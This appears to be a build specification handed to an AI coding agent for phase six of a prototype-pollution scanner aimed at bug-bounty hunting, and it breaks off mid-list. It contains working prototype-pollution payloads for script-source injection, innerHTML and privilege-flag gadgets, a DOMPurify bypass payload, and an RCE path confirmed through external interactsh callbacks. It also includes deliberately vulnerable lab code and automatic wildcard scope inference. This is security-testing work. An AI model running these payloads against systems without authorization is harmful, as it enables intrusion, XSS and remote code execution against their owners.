# PPHunter — Phase 6 Agent Prompt
# Confirmation Engine + Full Pipeline Automation

---

## CONTEXT

Phase 1: 22 tests — crawler, JS analyzer, CSPP, gadget matching
Phase 2: 47 tests — SSPP, OOB, WAF encoder, PoC synthesizer, reporter
Phase 3: 55 tests — Lab, postMessage, GraphQL recon, AI layer, integration tests
Phase 4: 86 tests — auth, rate limiter, FP checker, report formats, smoke mode
Phase 5: TBD — scope guard, session store, profiler, gadget expansion, diff, bundler

---

## THE PROBLEM PHASE 6 SOLVES

Every finding PPHunter currently produces ends in one of two states:

State A: "Pollution confirmed. Gadget chain theoretically viable based on library version."
State B: "SSPP confirmed via json_spaces technique."

State A is what gets closed as Informational on HackerOne. Triagers need to see the gadget
fire. They need a screenshot of the alert dialog. They need the OOB DNS callback timestamp.
They need proof the polluted property reached the dangerous sink, not just that it could have.

Phase 6 closes the gap between State A and confirmed exploitation evidence.

Additionally, the tool currently requires multiple flags and prior knowledge of the target.
Phase 6 makes it a single command: `pphunter https://app.example.com` — scope is inferred,
all modules run automatically, the full chain executes, confirmation evidence is collected.

---

## RESEARCH BASIS FOR PHASE 6 DESIGN

The following academic and practitioner findings inform every design decision:

**GHunter (USENIX Security 2024) — KTH Royal Institute of Technology:**
The key insight is that dynamic analysis guarantees a polluted property reaches a sink — not
just that it theoretically could. GHunter's pipeline: observe which undefined property accesses
occur during normal runtime API usage → these are the pollutable properties → confirm whether
they reach dangerous sinks. PPHunter's gadget confirmer is built on this principle.

**Dasty (ACM WWW 2024) — dynamic taint analysis:**
Dasty found 631 packages where code flows may reach dangerous sinks, and manually verified 49.
The lesson: automated taint analysis narrows candidates, manual verification confirms. PPHunter
automates the verification step using Playwright's real browser execution.

**s1r1us research — gadget firing in production apps:**
The finding: thousands of apps are vulnerable to PP but lack usable gadgets. The fix is scanning
JS bundles for DOM sinks (innerHTML, srcdoc, createElement, eval, script.src) and matching them
to gadget properties. PPHunter's DOM sink scanner does exactly this before attempting confirmation.

**protoStalker (2024) — Chrome DevTools plugin:**
Visualizes prototype chain writes in real-time and flags writes to globally dangerous keys
(onerror, innerHTML, srcdoc, id). PPHunter injects equivalent hooking logic via Playwright's
`add_init_script` before page load, logging every prototype chain property access.

**ppfuzz 2.0 (2025) — WebSocket and HTTP/2 support:**
WebSocket endpoints are a significant blind spot in current tooling. Phase 6 adds WebSocket
PP injection as a first-class surface type.

**CVE-2024-45801 — DOMPurify prototype pollution bypass:**
DOMPurify is loaded specifically to prevent XSS. When PP can bypass DOMPurify, the impact is
maximum. Phase 6 tests this pattern automatically when DOMPurify is detected in the bundle.

**PortSwigger "Widespread Prototype Pollution Gadgets" research:**
11 confirmed universal gadgets in browser APIs including fetch() credential control, script src
injection, and more. These are now in the gadget DB and Phase 6 confirms their reachability.

---

## PHASE 6 MISSION

Build a confirmation engine that proves vulnerabilities, not just detects them. And wrap the
entire toolchain in a zero-configuration entry point that runs everything from a single URL.

Build and test:

1. `endpoint_enumerator.py` — Full endpoint discovery from a domain alone
2. `dom_sink_scanner.py` — Scan JS bundles for dangerous sinks before firing gadgets
3. `property_access_hooker.py` — Inject prototype chain access logging into Playwright
4. `gadget_confirmer.py` — Confirm gadgets actually fire using real browser execution
5. `websocket_surface.py` — WebSocket endpoint detection and PP injection
6. `sanitizer_bypass.py` — DOMPurify and sanitize-html PP bypass detection
7. `interactsh_client.py` — Production OOB integration replacing the local mock
8. `confirmation_evidence.py` — Screenshots, dialog captures, OOB timestamps as evidence
9. Updated `cli.py` — Single command entry point: `pphunter <url>`
10. Updated `lab/app.py` — Add confirmation targets: XSS gadget page, WebSocket handler,
    DOMPurify integration

All prior tests must still pass. Phase 6 adds new tests for each module.

---

## PHASE 6 PIPELINE: THE FULL AUTOMATIC FLOW

When the user runs `pphunter https://app.example.com`, this executes in full with no
additional flags required:

```
Stage 1 — DISCOVER
  endpoint_enumerator     → finds all endpoints from domain alone
  target_profiler         → fingerprints target type, WAF, framework
  crawler (stealth)       → crawls with realistic browser fingerprint
  js_analyzer             → fingerprints all libraries
  dom_sink_scanner        → scans bundles for dangerous sinks
  property_access_hooker  → injects prototype access logging

Stage 2 — DETECT
  input_surface           → enumerates all surfaces including WS, postMessage
  cspp_detector           → heap diff detection on all surfaces
  sspp_detector           → black-box server-side detection, auto-revert
  websocket_surface       → WebSocket PP injection
  graphql_recon           → schema reconstruction
  false_positive_checker  → eliminates noise

Stage 3 — CONFIRM (the new stage)
  gadget_confirmer        → fires gadgets, captures evidence
  sanitizer_bypass        → tests DOMPurify/sanitize-html bypass if present
  interactsh_client       → confirms OOB callbacks for SSPP RCE path
  confirmation_evidence   → screenshots, dialog captures, timestamps

Stage 4 — REPORT
  gadget_matcher          → matches confirmed + library to chains
  poc_synthesizer         → generates submission-ready PoCs
  evidence_bundler        → packages everything into disclosure ZIP
  ai_layer                → interprets findings if --analyze
  reporter                → JSON + MD + HTML output
```

Zero required configuration. Scope defaults to the target's registered domain plus any
subdomains discovered during enumeration. Rate limiter activates automatically at 2 req/sec.
Stealth mode activates automatically if WAF is detected.

---

## MODULE BUILD INSTRUCTIONS

---

### 1. endpoint_enumerator.py

**The problem it solves:** The current crawler only finds endpoints the browser visits during
normal navigation. Hidden API routes, versioned endpoints (/api/v1/ vs /api/v2/), and admin
paths are invisible without active discovery. This module finds them.

**Five discovery methods, all run in sequence:**

**Method 1 — JS bundle extraction:**
Scan all JS bundle content in session.js_contents for URL-like strings:
```python
ENDPOINT_PATTERNS = [
    r'["\'](/api/[^"\'?\s]+)',
    r'["\'](\/v\d+\/[^"\'?\s]+)',
    r'["\'](\/graphql[^"\'?\s]*)',
    r'fetch\s*\(\s*["\']([^"\']+)["\']',
    r'axios\.[a-z]+\s*\(\s*["\']([^"\']+)["\']',
    r'\.get\s*\(\s*["\']([^"\']{3,50})["\']',
    r'\.post\s*\(\s*["\']([^"\']{3,50})["\']',
]
```
These patterns catch hardcoded API paths in both raw JS and minified bundles.

**Method 2 — Common path probe:**
Probe a curated list of high-value paths. Make HEAD requests only (no body, minimal footprint).
Flag any returning 200, 401, 403, or 405 (method not allowed = endpoint exists):
```python
COMMON_PATHS = [
    "/api", "/api/v1", "/api/v2", "/api/v3",
    "/graphql", "/api/graphql", "/query",
    "/swagger.json", "/openapi.json", "/api-docs",
    "/swagger/v1/swagger.json", "/.well-known/openapi",
    "/api/users", "/api/user", "/api/auth", "/api/login",
    "/api/admin", "/api/config", "/api/settings",
    "/api/health", "/api/status", "/api/version",
    "/api/me", "/api/profile", "/api/account",
    "/v1/users", "/v2/users", "/v1/auth",
]
```
All probes go through ScopeGuard and RateLimiter. HEAD only — never GET.

**Method 3 — Wayback Machine CDX API:**
Query `https://web.archive.org/cdx/search/cdx?url={domain}/*&output=json&fl=original&collapse=urlkey`
to retrieve all historically observed URLs for the domain. Filter to unique paths only.
Validate each against current scope. This finds endpoints that existed in previous versions
of the app but may still be accessible.

```python
async def query_wayback(domain: str, scope_guard: ScopeGuard) -> list[str]:
    async with httpx.AsyncClient() as client:
        response = await client.get(
            f"https://web.archive.org/cdx/search/cdx",
            params={
                "url": f"{domain}/*",
                "output": "json",
                "fl": "original",
                "collapse": "urlkey",
                "limit": "500"
            },
            timeout=15.0
        )
        if response.status_code != 200:
            return []
        urls = [row[0] for row in response.json()[1:]]  # skip header row
        return scope_guard.filter_urls(urls)
```

**Method 4 — robots.txt and sitemap.xml:**
Fetch and parse both. robots.txt `Disallow:` entries are high-value — developers hide sensitive
paths there. sitemap.xml contains the canonical URL list.

**Method 5 — HTTP method enumeration:**
For each discovered endpoint, probe with OPTIONS to see which HTTP methods are allowed.
An endpoint that accepts PUT or DELETE when you expected only GET is a business logic finding
in itself.

**Output:**
```python
@dataclass
class DiscoveredEndpoint:
    url: str
    method: str                # "GET" | "POST" | "PUT" | "DELETE" | "PATCH" | "OPTIONS"
    status_code: int
    source: str                # "js_bundle" | "common_path" | "wayback" | "robots" | "sitemap"
    accepts_json: bool         # True if content-type: application/json accepted
    auth_required: bool        # True if returns 401/403 without auth
    interesting: bool          # True if 401/403/405 (exists but restricted)
```

**Test for endpoint_enumerator.py:**
- Add `/api/v1/users`, `/api/admin` to Lab app, confirm they are discovered via common_path probe
- Add a URL string `"/api/secret"` to Lab's bundle.js, confirm it is extracted via js_bundle method
- Mock Wayback CDX response with 3 URLs, assert all 3 returned and scope-filtered
- Assert HEAD-only probing (never GET) in all methods

---

### 2. dom_sink_scanner.py

**The problem it solves:** Before attempting to fire a gadget, you need to know which dangerous
DOM sinks actually exist in the target's JavaScript. Firing a gadget that has no reachable sink
wastes time and generates noise. This module scans first.

```python
@dataclass
class SinkOccurrence:
    sink_type: str           # "innerHTML" | "srcdoc" | "script_src" | "eval" |
                             #  "document_write" | "onerror" | "fetch_creds" | "transport_url"
    pattern_found: str       # the exact code pattern that matched
    source_url: str          # which JS file it was found in
    context: str             # 60-char snippet around the match for human review
    gadget_keys: list[str]   # which Object.prototype keys could reach this sink
    confidence: str          # "high" | "medium" | "low"
```

**Sink patterns to detect:**

```python
SINK_PATTERNS = {
    "innerHTML": [
        r'\.innerHTML\s*=',
        r'\.innerHTML\s*\+=',
        r'innerHTML\s*:\s*',  # object assignment
    ],
    "srcdoc": [
        r'\.srcdoc\s*=',
        r'srcdoc\s*:\s*',
    ],
    "script_src": [
        r'script\.src\s*=',
        r'\.src\s*=.*transport',
        r'transport_url',
        r'scriptSrc',
    ],
    "eval": [
        r'\beval\s*\(',
        r'new\s+Function\s*\(',
        r'setTimeout\s*\(\s*[^,)]+,',   # setTimeout with string arg
        r'setInterval\s*\(\s*[^,)]+,',
    ],
    "document_write": [
        r'document\.write\s*\(',
        r'document\.writeln\s*\(',
    ],
    "onerror": [
        r'\.onerror\s*=',
        r'onerror\s*:\s*',
    ],
    "fetch_creds": [
        r'credentials\s*:\s*',  # fetch() credentials property
        r'fetch\s*\([^)]+credentials',
    ],
    "node_options": [
        r'NODE_OPTIONS',
        r'child_process',
        r'execSync\s*\(',
        r'exec\s*\(',
        r'fork\s*\(',
        r'spawn\s*\(',
    ],
}
```

**Gadget key mapping:**
For each sink type, which gadget keys are known to reach it:
```python
SINK_TO_GADGET_KEYS = {
    "innerHTML": ["innerHTML", "html", "content", "body"],
    "srcdoc": ["srcdoc"],
    "script_src": ["transport_url", "scriptSrc", "src"],
    "eval": ["sourceURL", "outputFunctionName", "ssrCssVars"],
    "onerror": ["onerror"],
    "fetch_creds": ["credentials"],
    "node_options": ["NODE_OPTIONS", "shell", "argv0", "execArgv"],
}
```

**Integration:** dom_sink_scanner runs immediately after js_analyzer, before any gadget
confirmation attempts. Its output tells gadget_confirmer which sinks are worth testing.

**Test for dom_sink_scanner.py:**
- Add `element.innerHTML = config.html` to Lab's bundle.js, assert `innerHTML` sink detected
- Add `script.src = config.transport_url` to bundle.js, assert `script_src` sink detected with
  `transport_url` in gadget_keys
- Assert `confidence="high"` when pattern appears in assignment context
- Assert scanner handles minified JS (no spaces around `=`) correctly

---

### 3. property_access_hooker.py

**The problem it solves:** DOM sink scanning finds static patterns in bundles. But minified
code often renames variables. The property access hooker takes a dynamic approach — it injects
a script before page load that logs every time the prototype chain is accessed for a dangerous
property. This catches gadgets that static analysis misses.

**The technique:**
Before page navigation, inject via `context.add_init_script()`:

```javascript
(function() {
    const DANGEROUS_KEYS = [
        'innerHTML', 'srcdoc', 'src', 'href', 'onerror', 'onload',
        'transport_url', 'scriptSrc', 'credentials', 'NODE_OPTIONS',
        'shell', 'argv0', 'execArgv', 'outputFunctionName', 'sourceURL'
    ];

    const accesses = [];

    DANGEROUS_KEYS.forEach(function(key) {
        const original = Object.getOwnPropertyDescriptor(Object.prototype, key);
        if (original) return; // already defined on prototype — skip

        Object.defineProperty(Object.prototype, key, {
            get: function() {
                // Log that this key was accessed on the prototype chain
                accesses.push({
                    key: key,
                    timestamp: Date.now(),
                    stack: (new Error()).stack.split('\n').slice(1, 4).join(' | ')
                });
                return undefined; // return undefined — same as if property didn't exist
            },
            configurable: true,
            enumerable: false
        });
    });

    window.__pphunter_accesses = accesses;
})();
```

After page loads and normal user-flow navigation completes, retrieve the log:
```python
accesses = await page.evaluate("() => window.__pphunter_accesses || []")
```

Any key in `accesses` was accessed from the prototype chain during normal page execution.
These are live gadget candidates — the polluted value would be read if it existed.

**Output:**
```python
@dataclass
class PrototypeAccess:
    key: str             # the dangerous property key that was accessed
    timestamp: int       # ms since page load
    call_stack: str      # abbreviated call stack at access time
    gadget_viable: bool  # True if this key is in the gadget DB
```

**Important:** After collecting accesses, remove all hooks:
```python
await page.evaluate("""
    () => {
        const keys = ['innerHTML', 'srcdoc', ...];
        keys.forEach(k => {
            try { delete Object.prototype[k]; } catch(e) {}
        });
    }
""")
```

**Test:**
- Load Lab's bundle.js (which has `config.transport_url` pattern), assert `transport_url`
  appears in accesses after page loads
- Assert hooks are removed after collection
- Assert no false keys in accesses (only keys that were actually accessed)

---

### 4. gadget_confirmer.py

**This is the core Phase 6 module. The confirmation engine.**

Takes confirmed PP (CSPPResult or SSPPResult) + a list of viable gadgets (from gadget_matcher
+ DOM sink scanner + property access hooker) → fires each gadget using a safe marker payload
→ confirms whether the gadget actually executes → captures evidence.

```python
@dataclass
class GadgetConfirmation:
    gadget_id: str
    confirmed: bool
    confirmation_method: str   # "dialog_capture" | "dom_marker" | "oob_callback" | "response_change"
    evidence: ConfirmationEvidence
    payload_used: str
    time_to_confirm_ms: int
    false_positive_risk: str   # "low" | "medium" | "high"
```

```python
async def confirm_gadget(
    page: Page,
    cspp_result: CSPPResult,
    gadget: GadgetMatch,
    sink_occurrences: list[SinkOccurrence],
    proto_accesses: list[PrototypeAccess],
    oob: OOBCallback | None = None,
    baseline: dict = None
) -> GadgetConfirmation
```

**Confirmation methods by gadget type:**

---

#### Method 1 — XSS via Dialog Capture

For gadgets with `impact="XSS"`.

Protocol:
1. Set up Playwright dialog handler BEFORE injection:
   ```python
   dialog_received = []
   async def handle_dialog(dialog):
       dialog_received.append({
           "type": dialog.type,
           "message": dialog.message,
           "url": page.url
       })
       await dialog.dismiss()  # always dismiss — never accept unknown dialogs
   page.on("dialog", handle_dialog)
   ```

2. Inject the gadget payload into the confirmed PP source. Use the gadget's payload_template
   with `{XSS_PAYLOAD}` replaced by a unique marker:
   ```python
   marker = f"pphunter_xss_{uuid4().hex[:8]}"
   xss_payload = f"alert('{marker}')"
   ```
   Why a unique marker instead of `alert(document.domain)`? Because `document.domain` could
   legitimately fire from other code. A UUID marker is unambiguous proof.

3. Navigate the page normally (simulate user interaction: scroll, click a link, etc.)

4. Wait for dialog event with a 5-second timeout.

5. If dialog fires AND `dialog.message == marker` → XSS confirmed.

6. Record everything in ConfirmationEvidence (see module 8).

7. Clean up: reload page to clear pollution.

**If dialog does not fire:**
Check DOM for the marker string:
```python
dom_content = await page.evaluate("() => document.documentElement.innerHTML")
if marker in dom_content:
    # XSS marker appeared in DOM — may be stored or reflected but not executed yet
    # Still valuable evidence — flag as "dom_injection_confirmed" not "xss_confirmed"
```

---

#### Method 2 — Script Source Injection Confirmation

For gadgets where sink is `script.src` / `transport_url`.

Protocol:
1. Inject `Object.prototype.transport_url = "data:,window.__pphunter_script_fired=true"`
   into the page via Playwright evaluate (simulating what the confirmed PP source would do).

2. Navigate/reload the page.

3. Check:
   ```python
   result = await page.evaluate("() => window.__pphunter_script_fired === true")
   ```

4. If `result == True` → script source injection confirmed. The data: URL executed.

5. This confirms the transport_url gadget chain is live in this application.

---

#### Method 3 — DOM Mutation Confirmation

For innerHTML / srcdoc gadgets.

Protocol:
1. Set up a MutationObserver in Playwright before injection:
   ```javascript
   window.__pphunter_mutations = [];
   new MutationObserver(function(mutations) {
       mutations.forEach(function(m) {
           if (m.type === 'childList' || m.type === 'attributes') {
               window.__pphunter_mutations.push({
                   type: m.type,
                   target: m.target.tagName,
                   value: m.target.innerHTML ? m.target.innerHTML.substring(0, 100) : null
               });
           }
       });
   }).observe(document.body, {childList: true, subtree: true, attributes: true});
   ```

2. Inject the gadget payload:
   `Object.prototype.innerHTML = "<span id='pphunter_marker'>CONFIRMED</span>"`

3. Navigate page normally.

4. Check mutations:
   ```python
   mutations = await page.evaluate("() => window.__pphunter_mutations")
   confirmed = any("pphunter_marker" in (m.get("value") or "") for m in mutations)
   ```

5. If confirmed → innerHTML gadget is live and controllable.

---

#### Method 4 — SSPP OOB Confirmation (RCE Path)

For server-side gadgets with `impact="RCE"`.

This is already implemented in sspp_detector.py. Phase 6 makes it production-ready by
replacing the local mock OOB with real interactsh (see module 7).

Protocol:
1. SSPP must already be confirmed (json_spaces or charset technique).
2. Send the NODE_OPTIONS payload via interactsh_client (not local mock).
3. Wait for real DNS callback with timeout.
4. If received → confirmed RCE-viable path with OOB timestamp as evidence.

---

#### Method 5 — Response Behavior Confirmation

For privilege escalation / auth bypass gadgets (`impact="AUTHBYPASS"`).

Protocol:
1. Inject `Object.prototype.isAdmin = true` (or relevant privilege flag from gadget template).
2. Make the same authenticated request that was captured during crawl.
3. Compare response to baseline:
   - Different HTTP status?
   - Different response fields present?
   - Different data in response body (e.g., admin fields now visible)?
4. If behavior changed → privilege escalation gadget confirmed.

This technique is careful: we compare structural differences (field names, status codes),
not data values. Never log or store actual response data contents.

---

**Test for gadget_confirmer.py:**

Add to Lab's bundle.js and index.html:
```javascript
// XSS gadget target — reads from prototype chain
var config = {};
if (config.transport_url) {
    var s = document.createElement('script');
    s.src = config.transport_url;
    document.body.appendChild(s);
}

// innerHTML gadget target
var container = document.getElementById('content');
if (container) {
    container.innerHTML = config.htmlContent || '<p>Default content</p>';
}
```

Tests:
- Confirm XSS gadget: inject `transport_url` = `data:,alert('${marker}')` → dialog captured
- Confirm innerHTML: inject `htmlContent` with marker → DOM mutation detected
- Assert dialog handler always calls `dialog.dismiss()` — never `dialog.accept()`
- Assert all confirmation evidence includes screenshot
- Assert gadgets that don't fire return `confirmed=False`, not an exception

---

### 5. websocket_surface.py

WebSocket endpoints are completely invisible to HTTP-only scanners. ppfuzz 2.0 added WS
support in 2025 for this reason. Phase 6 adds it to PPHunter.

**Detection:**
During crawl, Playwright's network interception captures WebSocket connections:
```python
page.on("websocket", lambda ws: ws_sessions.append({
    "url": ws.url,
    "messages_sent": [],
    "messages_received": []
}))

# Also capture messages
ws.on("framesent", lambda frame: ws_sessions[-1]["messages_sent"].append(frame.payload))
ws.on("framereceived", lambda frame: ws_sessions[-1]["messages_received"].append(frame.payload))
```

**Injection:**
For each detected WebSocket session, attempt PP injection via `ws.send()`:
```python
ws_payloads = [
    '{"__proto__": {"pphunter_test": "1"}}',
    '{"constructor": {"prototype": {"pphunter_test": "1"}}}',
]
```

After each injection, check heap:
```python
result = await page.evaluate("""
    () => Object.prototype.hasOwnProperty('pphunter_test')
""")
```

**Output:**
```python
@dataclass
class WebSocketSurface:
    url: str
    protocol: str | None       # WebSocket sub-protocol if any
    message_format: str        # "json" | "text" | "binary" | "unknown"
    pp_vulnerable: bool        # True if pollution confirmed via WS message
    payload_used: str | None
```

**Add to Lab:**
```python
# In lab/app.py — add WebSocket route
import aiohttp

async def websocket_handler(request):
    ws = web.WebSocketResponse()
    await ws.prepare(request)
    async for msg in ws:
        if msg.type == aiohttp.WSMsgType.TEXT:
            try:
                data = json.loads(msg.data)
                # Vulnerable: merge incoming WS data into app state
                deep_merge(app_state, data)
                await ws.send_str(json.dumps({"received": True}))
            except Exception:
                await ws.send_str(json.dumps({"error": "parse_error"}))
    return ws

app.router.add_get('/ws', websocket_handler)
```

**Update Lab's index.html:**
```javascript
// WebSocket connection (so crawler detects it)
const ws = new WebSocket('ws://' + location.host + '/ws');
ws.onmessage = function(e) { console.log('ws:', e.data); };
ws.onopen = function() { ws.send(JSON.stringify({type: 'init'})); };
```

**Test:**
- Start Lab with WebSocket route
- Crawler detects the /ws endpoint
- websocket_surface injects PP payload via WS
- Assert `pp_vulnerable=True` on Lab's WS endpoint

---

### 6. sanitizer_bypass.py

If a target uses DOMPurify or sanitize-html, a PP bypass that defeats it is a critical finding.
Phase 6 tests this automatically.

**Library detection:**
js_analyzer already fingerprints loaded libraries. This module checks for:
- `dompurify` in detected libraries
- `sanitize-html` in detected libraries
- Any library with `sanitize`, `purify`, or `escape` in the name

**DOMPurify bypass (CVE-2024-45801 pattern):**

Protocol:
1. Check if DOMPurify version ≤ 3.0.8
2. Inject: `Object.prototype.after = function() { return "<img onerror=alert(1)>"; }`
   (This exploits the `Node.prototype.after` pollution that bypasses SAFE_FOR_TEMPLATES)
3. Run DOMPurify.sanitize() in the browser context:
   ```python
   result = await page.evaluate("""
       () => {
           if (typeof DOMPurify === 'undefined') return null;
           return DOMPurify.sanitize('<b>test</b>', {SAFE_FOR_TEMPLATES: true});
       }
   """)
   ```
4. If the result contains `<img onerror` → DOMPurify bypass confirmed.

**sanitize-html bypass:**
1. Check if sanitize-html is present in bundle
2. Inject: `Object.prototype.allowedTags = ['script']`
3. Check if sanitized output now allows `<script>` tags.

**Output:**
```python
@dataclass
class SanitizerBypassResult:
    library: str              # "dompurify" | "sanitize-html"
    version: str
    cve: str | None
    bypass_confirmed: bool
    bypass_method: str
    evidence: str             # sanitized output that proves bypass
```

**Add to Lab:**
```javascript
// In bundle.js — add DOMPurify simulation
var DOMPurify = (function() {
    return {
        VERSION: '3.0.8',
        sanitize: function(html, config) {
            // Simplified vulnerable implementation
            var clean = html.replace(/<script/gi, '');
            // Bug: reads from prototype — vulnerable to pollution
            var safeForTemplates = config && config.SAFE_FOR_TEMPLATES;
            if (safeForTemplates && Object.prototype.after) {
                // This is the CVE-2024-45801 pattern
                return html + Object.prototype.after();
            }
            return clean;
        }
    };
})();
```

**Test:**
- Detect DOMPurify 3.0.8 in Lab bundle
- Inject `Object.prototype.after` gadget
- Assert DOMPurify bypass confirmed and evidence contains the injected markup

---

### 7. interactsh_client.py

Replace the local OOB mock with real interactsh integration for production use.

**Two modes:**

**Mode 1 — Self-hosted interactsh:**
```python
class InteractshClient:
    def __init__(self, server_url: str = "https://oast.pro", token: str | None = None)
    async def get_interaction_id(self) -> str
    async def get_payload_host(self) -> str    # returns "{id}.{server}"
    async def poll_interactions(self, interaction_id: str, timeout: int = 30) -> list[dict]
    async def close(self) -> None
```

**Mode 2 — Local mock (test fallback):**
When `server_url` is not provided or unreachable, falls back to Phase 2's `oob_handler.py`.
This ensures tests never require external network access.

**Integration with sspp_detector:**
Replace `oob.get_payload_host()` call with `interactsh_client.get_payload_host()`.

**CLI flag:**
```bash
pphunter https://app.example.com --oob-server https://oast.pro --oob-token YOUR_TOKEN
```

Without `--oob-server`, the tool runs in local mock mode — OOB DNS confirmation is not
available but everything else works.

**Test:**
- Mock the interactsh HTTP API (httpx mock)
- Assert `get_payload_host()` returns correctly formatted host string
- Assert `poll_interactions()` returns interaction data from mock response
- Assert graceful fallback to local mock when server is unreachable

---

### 8. confirmation_evidence.py

Every confirmed gadget gets a complete evidence package that a triager can verify immediately.

```python
@dataclass
class ConfirmationEvidence:
    finding_id: str
    gadget_id: str
    confirmation_method: str
    timestamp: str

    # XSS evidence
    dialog_message: str | None        # exact alert() content
    dialog_screenshot: bytes | None   # PNG screenshot of dialog firing

    # DOM evidence
    dom_marker_found: bool
    dom_snippet: str | None           # 200-char DOM excerpt containing marker

    # OOB evidence
    oob_host: str | None
    oob_callback_received: bool
    oob_callback_timestamp: str | None
    oob_callback_source_ip: str | None

    # Response evidence (for AUTHBYPASS)
    baseline_status: int | None
    confirmed_status: int | None
    response_diff_fields: list[str] | None

    # Metadata
    payload_used: str
    target_url: str
    browser_url: str                  # exact URL in browser at confirmation time
```

**Screenshot capture:**
```python
async def capture_confirmation_screenshot(page: Page, finding_id: str) -> bytes:
    screenshot = await page.screenshot(
        type="png",
        full_page=False,  # viewport only — don't capture entire page scroll
        clip={"x": 0, "y": 0, "width": 1280, "height": 720}
    )
    return screenshot
```

Screenshots are stored in the evidence bundle under `evidence/{finding_id}/confirmation.png`.

**Evidence in report:**
Add `confirmation_evidence` array to the JSON report. Each item maps a `finding_id` to its
`ConfirmationEvidence` object. The HTML report displays the screenshot inline.

---

### 9. Updated cli.py — Single Command Entry Point

**The goal:** `pphunter https://app.example.com` runs everything.

```bash
# Minimal — just give it a URL
pphunter https://app.example.com

# With auth
pphunter https://app.example.com --auth cookie --auth-value "session=abc123"

# With OOB
pphunter https://app.example.com --oob-server https://oast.pro

# Passive only (no injection)
pphunter https://app.example.com --smoke

# Output to specific file
pphunter https://app.example.com --output /tmp/report

# Verbose progress
pphunter https://app.example.com --verbose
```

**Defaults when no flags provided:**
- `--scope`: inferred from target's registered domain (e.g. `example.com` → scope is `*.example.com`)
- `--modules`: all
- `--rate`: 2.0 req/sec (overridden to 0.5 if profiler detects WAF)
- `--format`: all (json + md + html)
- `--output`: `./pphunter_report_{timestamp}`
- `--bundle`: True (always creates disclosure ZIP)
- `--graphql`: True (always runs if GraphQL detected)

**Scope inference:**
```python
def infer_scope(target_url: str) -> list[str]:
    from urllib.parse import urlparse
    import tldextract
    parsed = urlparse(target_url)
    extracted = tldextract.extract(parsed.hostname)
    registered_domain = f"{extracted.domain}.{extracted.suffix}"
    return [
        registered_domain,
        f"*.{registered_domain}",
        parsed.hostname  # always include the exact target hostname
    ]
```

Add `tldextract` to requirements.txt.

**Progress output with rich:**
Show a live table as each stage completes:
```
PPHunter v0.3.0 — https://app.example.com

Stage 1 — Discovery
  [✓] Endpoint enumeration      47 endpoints found
  [✓] Target profiling          Next.js/Cloudflare WAF — stealth mode active
  [✓] Crawl                     12 scripts, 8 JSON endpoints
  [✓] JS analysis               lodash@4.17.11, jquery@3.3.1 (2 libraries)
  [✓] DOM sink scan             3 sinks: innerHTML, transport_url, onerror
  [✓] Property access hooks     2 prototype accesses: transport_url, innerHTML

Stage 2 — Detection
  [✓] CSPP (url_hash)           CONFIRMED — tier1_canonical
  [✓] CSPP (postMessage)        Not confirmed
  [✓] SSPP (json_spaces)        CONFIRMED — json_spaces technique
  [✓] WebSocket                 CONFIRMED — ws://app.example.com/ws vulnerable
  [✓] False positive check      2/2 confirmed true positives

Stage 3 — Confirmation
  [✓] XSS gadget (transport_url) CONFIRMED — dialog captured, screenshot saved
  [✓] innerHTML gadget           CONFIRMED — DOM mutation detected
  [✓] SSPP RCE path             CONFIRMED — OOB DNS callback received
  [✓] DOMPurify bypass          NOT DETECTED — DOMPurify not present

Stage 4 — Report
  [✓] Gadget matching           3 chains: XSS(7.4), XSS(6.1), RCE(9.0)
  [✓] PoC synthesis             3 packages + 6 WAF variants each
  [✓] Evidence bundled          pphunter_disclosure_20260321.zip

FINDINGS: 3 confirmed | 2 HIGH | 1 CRITICAL
```

---

## LAB UPDATES FOR PHASE 6

Add to `lab/app.py` and `lab/static/`:

1. `GET /ws` — WebSocket handler with vulnerable deep merge (already specified in module 5)
2. `GET /api/v1/users` — versioned API endpoint (for endpoint_enumerator common_path test)
3. `GET /api/admin` — returns 401 without auth (for interesting endpoint detection)
4. DOMPurify simulation in bundle.js (already specified in module 6)
5. transport_url and innerHTML gadget targets in index.html (already specified in module 4)
6. A `/robots.txt` with `Disallow: /api/admin` (for robots.txt endpoint discovery)

---

## BUILD DISCIPLINE — PHASE 6

The build must follow this exact sequence. No skipping. Each step must pass before the next.

```
Step 0:  Ensure Phase 5 is complete and all prior tests pass
         pytest tests/ integration_tests/ -v → all pass

Step 1:  Update lab/ — add WS route, versioned API, admin route, robots.txt,
         DOMPurify sim in bundle, gadget targets in index.html
         → Verify all lab routes respond manually before proceeding

Step 2:  Build endpoint_enumerator.py
         → tests/test_endpoint_enumerator.py → must pass
         (Mock Wayback CDX API — never make real external requests in tests)

Step 3:  Build dom_sink_scanner.py
         → tests/test_dom_sink_scanner.py → must pass

Step 4:  Build property_access_hooker.py
         → tests/test_property_access_hooker.py → must pass
         (Requires Lab — uses integration test fixture)

Step 5:  Build websocket_surface.py
         → tests/test_websocket_surface.py → must pass
         (Requires Lab WebSocket route from Step 1)

Step 6:  Build gadget_confirmer.py — this is the core module, take the most time here
         Update lab/static/index.html with gadget targets (Step 1)
         → tests/test_gadget_confirmer.py → mandatory:
           - XSS dialog captured (transport_url gadget)
           - innerHTML DOM mutation confirmed
           These two must show CONFIRMED before proceeding

Step 7:  Build sanitizer_bypass.py
         → tests/test_sanitizer_bypass.py → must pass

Step 8:  Build interactsh_client.py (with local fallback)
         → tests/test_interactsh_client.py → must pass (mocked, no external calls)

Step 9:  Build confirmation_evidence.py
         → Integrate into gadget_confirmer.py
         → Assert screenshots are captured for confirmed XSS findings

Step 10: Update cli.py — single command entry point, scope inference, full pipeline
         pip install tldextract --break-system-packages

Step 11: Run full test suite:
         pytest tests/ integration_tests/ -v --asyncio-mode=auto → 0 failures

Step 12: Integration test — test_lab_phase6.py:
         Full pipeline from single URL input against Lab:
         - endpoint_enumerator finds /api/v1/users, /api/admin from common paths
         - dom_sink_scanner finds transport_url and innerHTML sinks in bundle.js
         - property_access_hooker detects prototype accesses during page load
         - cspp_detector confirms pollution
         - gadget_confirmer confirms XSS via dialog capture
         - websocket_surface confirms PP via WS injection
         - sanitizer_bypass detects DOMPurify bypass
         - Full report generated with confirmation_evidence
         This test is MANDATORY. All confirmations must show CONFIRMED.

Step 13: CLI end-to-end — single command:
         Start Lab, then:
         python -m pphunter http://127.0.0.1:{LAB_PORT}
         (No other flags — everything should run automatically)
         Verify:
           - Scope was inferred correctly
           - All stages ran
           - Report contains confirmation_evidence with screenshots
           - Disclosure ZIP created

Step 14: Report final output
```

---

## WHAT DONE LOOKS LIKE

Phase 6 is complete when:

1. `pytest tests/ integration_tests/ -v --asyncio-mode=auto` → 0 failures (all prior + Phase 6)

2. `test_lab_phase6.py` mandatory test passes with:
